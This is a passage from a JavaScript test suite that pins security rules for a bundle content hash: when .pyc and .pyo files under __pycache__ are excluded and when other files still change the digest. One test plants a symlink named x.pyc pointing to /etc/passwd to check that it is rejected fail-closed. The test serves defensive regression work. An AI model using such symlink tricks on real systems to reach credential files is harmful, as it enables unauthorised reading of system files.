  // ".pytest_cache" — a .pyc sitting directly inside a .pytest_cache dir is ordinary content.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.mkdirSync(path.join(dir, '.pytest_cache'), { recursive: true });
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, '.pytest_cache', 'y.pyc'), Buffer.from([1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, '.pytest_cache/y.pyc must still change the hash — the .pyc suffix rule only ever gates on a __pycache__ parent');
});

test('#3631 (security pin — closes the untested .pyo mutant): __pycache__/m.pyo is excluded exactly like a .pyc sibling', (t) => {
  // .pyo is on PYCACHE_FILE_SUFFIXES alongside .pyc but was never independently exercised anywhere in
  // the suite — a surviving mutant could delete the ".pyo" entry with nothing failing. Pins both halves:
  // excluded under __pycache__/, and still bound everywhere else.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.mkdirSync(path.join(dir, '__pycache__'), { recursive: true });
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, '__pycache__', 'm.pyo'), Buffer.from([1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.strictEqual(after, before, '__pycache__/m.pyo must be excluded from the digest exactly like __pycache__/m.pyc');
});

test('#3631 (security pin — closes the untested .pyo mutant): a root-level m.pyo DOES change the hash', (t) => {
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, 'm.pyo'), Buffer.from([1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'a root-level m.pyo (not under __pycache__) must still change the hash — it is legacy-importable content, same as a stray .pyc');
});

test('#3631 (GREEN — already passes today, pins ordering post-fix): a SYMLINK named x.pyc still makes bundleContentHash THROW (fail-closed)', { skip: process.platform === 'win32' }, (t) => {
  // Pins that the exclusion match must be applied AFTER the existing lstat/symlink rejection, never
  // before — a symlinked *.pyc is exactly the shape a naive "skip by suffix before lstat" fix would
  // silently pass through instead of rejecting.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.symlinkSync('/etc/passwd', path.join(dir, 'x.pyc'));
  assert.throws(() => consent.bundleContentHash(dir), /symlink/i, 'a symlinked *.pyc must still be rejected fail-closed');
});

// ---------------------------------------------------------------------------
// #3631 hardening — security regression pins. Two independent reviews found holes in the original
// exclusion: (HIGH) suppressing recursion into an excluded dir left it a permanently-unhashed region a
// declared surface could point into, and (the sourceless-legacy-.pyc vector) a bare .pyc anywhere was
// excluded by suffix alone even though CPython can import a sourceless .pyc outside __pycache__. Both
// holes are now closed: marker suppression is directory-only and never stops recursion, and the .pyc/
// .pyo suffix exclusion applies ONLY when the parent directory basename is exactly __pycache__.
// ---------------------------------------------------------------------------

test('#3631 (security pin — closes HIGH: excluded-dir recursion skip): __pycache__/run.js DOES change the hash', (t) => {
  // Pins the HIGH finding: skipping recursion into __pycache__ made it a permanently-unhashed region
  // that a declared hook script could point into. A non-.pyc file inside __pycache__ must still bind.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, '__pycache__'), { recursive: true });
  fs.writeFileSync(path.join(dir, '__pycache__', 'run.js'), 'module.exports = 1;\n', 'utf8');
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'a non-.pyc file inside __pycache__ must still change the hash');
});

test('#3631 (security pin — closes sourceless-legacy-.pyc vector): scripts/x.pyc DOES change the hash', (t) => {
  // A .pyc whose parent is NOT __pycache__ is a legacy sourceless bytecode file CPython can still
  // import directly — it must stay bound to the digest, regardless of how deep it is nested.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.mkdirSync(path.join(dir, 'scripts'), { recursive: true });
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, 'scripts', 'x.pyc'), Buffer.from([1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'scripts/x.pyc (parent is not __pycache__) must still change the hash');
});

test('#3631 (security pin — suffix rule is file-only): a DIRECTORY named cache.pyc/ containing inner.js DOES change the hash', (t) => {
  // Pins that the .pyc/.pyo suffix rule never applies to directories — a directory literally named
  // cache.pyc gets no marker suppression and no exclusion; its contents bind normally.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, 'cache.pyc'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'cache.pyc', 'inner.js'), 'module.exports = 1;\n', 'utf8');
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'a directory named cache.pyc must be hashed normally (marker + recursion), not excluded');
});

test('#3631 (security pin — recursion is unbounded depth): __pycache__/sub/deep.js DOES change the hash', (t) => {
  // Proves recursion into an excluded dir goes all the way down, not just one level — a nested
  // non-.pyc file several directories under __pycache__ must still bind.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, '__pycache__', 'sub'), { recursive: true });
  fs.writeFileSync(path.join(dir, '__pycache__', 'sub', 'deep.js'), 'module.exports = 1;\n', 'utf8');
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'a nested non-.pyc file under __pycache__ must still change the hash, at any depth');
});

void crypto; // reserved import; keep explicit.
